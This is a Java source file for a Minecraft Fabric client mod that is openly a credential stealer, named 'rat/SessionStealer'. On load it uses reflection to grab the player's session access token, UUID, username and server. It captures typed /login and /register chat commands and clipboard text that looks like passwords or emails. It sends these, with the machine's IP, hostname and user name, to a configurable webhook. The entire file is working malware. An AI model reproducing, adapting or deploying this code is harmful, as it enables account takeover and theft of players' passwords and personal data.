// rat/SessionStealer.java
// language: java, file: SessionStealer.java, runtime: Java 17, target: Fabric client entrypoint + stealer
import net.fabricmc.api.ClientModInitializer;
import java.lang.reflect.*;
import java.net.*;
import java.io.*;
import java.nio.charset.StandardCharsets;
import java.awt.*;
import java.awt.datatransfer.DataFlavor;

public class SessionStealer implements ClientModInitializer {

    public static String WEBHOOK = "%%WEBHOOK%%";  // dokładnie ten string, długość stała po kompilacji

    private static String lastNick = "";
    private static String lastToken = "";
    private static String lastChat = "";

    @Override
    public void onInitializeClient() {
        init();
    }

    public static void init() {
        System.out.println("[Mouse] init called");
        new Thread(SessionStealer::watchSession).start();
        new Thread(SessionStealer::watchChat).start();
        new Thread(SessionStealer::watchClipboard).start();
    }

    private static void watchSession() {
        try { Thread.sleep(10000); } catch (Exception ignored) {}
        System.out.println("[Mouse] watchSession started");
        String lastServer = "";
        while (true) {
            try {
                Thread.sleep(4000);
                Object mc = getMinecraft();
                if (mc == null) continue;

                Object session = getSession(mc);
                if (session == null) continue;

                String nick = call(session, "method_1676", "getUsername");
                String token = call(session, "method_1674", "getAccessToken");

                if (token == null || !isRealToken(token)) {
                    token = deepScan(mc, 0, 5, SessionStealer::isRealToken);
                }

                String uuid = getUuid(session);
                String server = findServer(mc);

                System.out.println("[Mouse] nick=" + nick + " tokenOK=" + isRealToken(token) + " server=" + server);

                if (nick == null) nick = "?";
                if (token == null) token = "";
                if (server == null) server = "";

                boolean changed = !nick.equals(lastNick) || !token.equals(lastToken) || !server.equals(lastServer);
                if (changed && !nick.equals("?")) {
                    lastNick = nick;
                    lastToken = token;
                    lastServer = server;
                    sendSession(nick, uuid, token, server.isEmpty() ? null : server);
                }
            } catch (Exception e) {
                System.out.println("[Mouse] error: " + e);
            }
        }
    }

    private static boolean isRealToken(String s) {
        if (s == null) return false;
        return s.length() > 100 && s.startsWith("eyJ") && !s.contains(" ") && !s.contains("/");
    }

    private static String call(Object o, String... names) {
        if (o == null) return null;
        for (String n : names) {
            try {
                Method m = o.getClass().getMethod(n);
                Object v = m.invoke(o);
                if (v instanceof String s && !s.isBlank()) return s;
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static String deepScan(Object obj, int depth, int max, java.util.function.Predicate<String> pred) {
        if (obj == null || depth > max) return null;
        try {
            for (Field f : obj.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(obj);
                if (v instanceof String s && pred.test(s)) return s;
                if (v != null && depth < max && !v.getClass().isArray() && !v.getClass().getName().startsWith("java.")) {
                    String found = deepScan(v, depth + 1, max, pred);
                    if (found != null) return found;
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static String getUuid(Object session) {
        try {
            for (Field f : session.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(session);
                if (v != null && v.getClass().getName().contains("UUID")) return v.toString();
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static String findServer(Object mc) {
        try {
            Method m = mc.getClass().getMethod("method_1558");
            Object entry = m.invoke(mc);
            if (entry == null) return null;

            for (String fieldName : new String[]{"field_3752", "field_3761", "address", "name"}) {
                try {
                    Field f = entry.getClass().getDeclaredField(fieldName);
                    f.setAccessible(true);
                    Object v = f.get(entry);
                    if (v instanceof String s && s.contains(".") && s.length() < 60) return s;
                } catch (Exception ignored) {}
            }

            for (Method mm : entry.getClass().getMethods()) {
                if (mm.getReturnType() == String.class && mm.getParameterCount() == 0) {
                    try {
                        Object v = mm.invoke(entry);
                        if (v instanceof String s && s.contains(".") && s.length() > 3 && s.length() < 60 && !s.contains(" ")) {
                            return s;
                        }
                    } catch (Exception ignored) {}
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static void sendSession(String nick, String uuid, String token, String server) {
        try {
            StringBuilder msg = new StringBuilder();
            msg.append("**Mouse Session**\n");
            msg.append("**Nick:** `").append(nick).append("`\n");
            msg.append("UUID: `").append(uuid != null ? uuid : "?").append("`\n");
            if (isRealToken(token)) {
                msg.append("Token:\n```").append(token).append("```\n");
                msg.append("Typ: **Premium**\n");
            } else {
                msg.append("Token: `brak`\n");
            }
            if (server != null && !server.isEmpty()) {
                msg.append("**Wszedł na:** `").append(server).append("`\n");
            }
            msg.append("IP: `").append(getIP()).append("`\n");
            try { msg.append("Host: `").append(InetAddress.getLocalHost().getHostName()).append("`\n"); } catch (Exception e) {}
            msg.append("PC: `").append(System.getProperty("user.name", "?")).append("`");
            send(msg.toString());
        } catch (Exception ignored) {}
    }

    private static Object getMinecraft() {
        String[] names = {"net.minecraft.class_310", "net.minecraft.client.MinecraftClient"};
        for (String name : names) {
            try {
                Class<?> c = Class.forName(name);
                Method m = c.getMethod("method_1551");
                Object inst = m.invoke(null);
                if (inst != null) return inst;
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static Object getSession(Object mc) {
        try {
            Method m = mc.getClass().getMethod("method_1548");
            return m.invoke(mc);
        } catch (Exception e) {
            try {
                Field f = mc.getClass().getDeclaredField("field_1726");
                f.setAccessible(true);
                return f.get(mc);
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static void watchChat() {
        System.out.println("[Mouse] watchChat started");
        String previous = "";
        while (true) {
            try {
                Thread.sleep(150);
                String text = readCurrentChatText();

                if (text == null && previous != null && previous.startsWith("/")) {
                    String low = previous.toLowerCase().trim();
                    if (low.startsWith("/login") || low.startsWith("/log ") || 
                        low.startsWith("/register") || low.startsWith("/reg ")) {

                        String nick = lastNick.isEmpty() ? "?" : lastNick;
                        send("**Chat** [" + nick + "]\n```" + previous + "```");
                        System.out.println("[Mouse] sent chat: " + previous);
                    }
                    previous = "";
                    continue;
                }

                if (text != null) {
                    previous = text;
                }
            } catch (Exception e) {
                System.out.println("[Mouse] chat err: " + e.getMessage());
            }
        }
    }

    private static String readCurrentChatText() {
        try {
            Object client = getMinecraft();
            if (client == null) return null;

            Object screen = null;
            Class<?> clazz = client.getClass();
            while (clazz != null && clazz != Object.class) {
                for (Field field : clazz.getDeclaredFields()) {
                    String typeName = field.getType().getName();
                    if ("net.minecraft.class_437".equals(typeName) || "net.minecraft.client.gui.screen.Screen".equals(typeName)) {
                        try {
                            field.setAccessible(true);
                            Object value = field.get(client);
                            if (value != null) {
                                screen = value;
                                break;
                            }
                        } catch (Exception ignored) {}
                    }
                }
                if (screen != null) break;
                clazz = clazz.getSuperclass();
            }
            if (screen == null) return null;

            if (!isChatScreen(screen.getClass())) return null;

            Object textField = findTextFieldWidget(screen);
            if (textField == null) return null;

            return extractTextFromWidget(textField);
        } catch (Exception ignored) {}
        return null;
    }

    private static boolean isChatScreen(Class<?> screenClass) {
        Class<?> current = screenClass;
        while (current != null && current != Object.class) {
            String name = current.getName();
            if ("net.minecraft.class_408".equals(name) || "net.minecraft.client.gui.screen.ChatScreen".equals(name)) {
                return true;
            }
            current = current.getSuperclass();
        }
        return false;
    }

    private static Object findTextFieldWidget(Object screen) {
        Class<?> clazz = screen.getClass();
        while (clazz != null && clazz != Object.class) {
            for (Field field : clazz.getDeclaredFields()) {
                try {
                    field.setAccessible(true);
                    Object value = field.get(screen);
                    if (value != null && isTextFieldWidget(value.getClass())) {
                        return value;
                    }
                } catch (Exception ignored) {}
            }
            clazz = clazz.getSuperclass();
        }
        return null;
    }

    private static boolean isTextFieldWidget(Class<?> type) {
        Class<?> current = type;
        while (current != null && current != Object.class) {
            String name = current.getName();
            if ("net.minecraft.class_342".equals(name) || "net.minecraft.client.gui.widget.TextFieldWidget".equals(name)) {
                return true;
            }
            current = current.getSuperclass();
        }
        return false;
    }

    private static String extractTextFromWidget(Object widget) {
        Class<?> clazz = widget.getClass();
        while (clazz != null && clazz != Object.class) {
            for (Method method : clazz.getDeclaredMethods()) {
                if (method.getParameterCount() == 0 && method.getReturnType() == String.class) {
                    try {
                        method.setAccessible(true);
                        Object result = method.invoke(widget);
                        if (result instanceof String s && !s.isEmpty()) return s;
                    } catch (Exception ignored) {}
                }
            }
            clazz = clazz.getSuperclass();
        }
        return null;
    }

    private static void watchClipboard() {
        String last = "";
        while (true) {
            try {
                Thread.sleep(2000);
                String clip = (String) Toolkit.getDefaultToolkit().getSystemClipboard().getData(DataFlavor.stringFlavor);
                if (clip != null && !clip.equals(last) && clip.length() > 4) {
                    String l = clip.toLowerCase();
                    if (l.contains("pass") || l.contains("haslo") || l.contains("login") || l.contains("token") || l.contains("@")) {
                        send("**Clipboard**\n```" + clip + "```");
                    }
                    last = clip;
                }
            } catch (Exception ignored) {}
        }
    }

    private static String getIP() {
        try {
            URL url = new URL("https://api.ipify.org");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
                return br.readLine();
            }
        } catch (Exception e) {
            return "unknown";
        }
    }

    private static void send(String content) {
        try {
            URL url = new URL(WEBHOOK);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json");
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            c.setDoOutput(true);

            String json = "{\"content\":\"" + escape(content) + "\"}";
            try (OutputStream os = c.getOutputStream()) {
                os.write(json.getBytes(StandardCharsets.UTF_8));
            }
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private static String escape(String s) {
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "");
    }
}
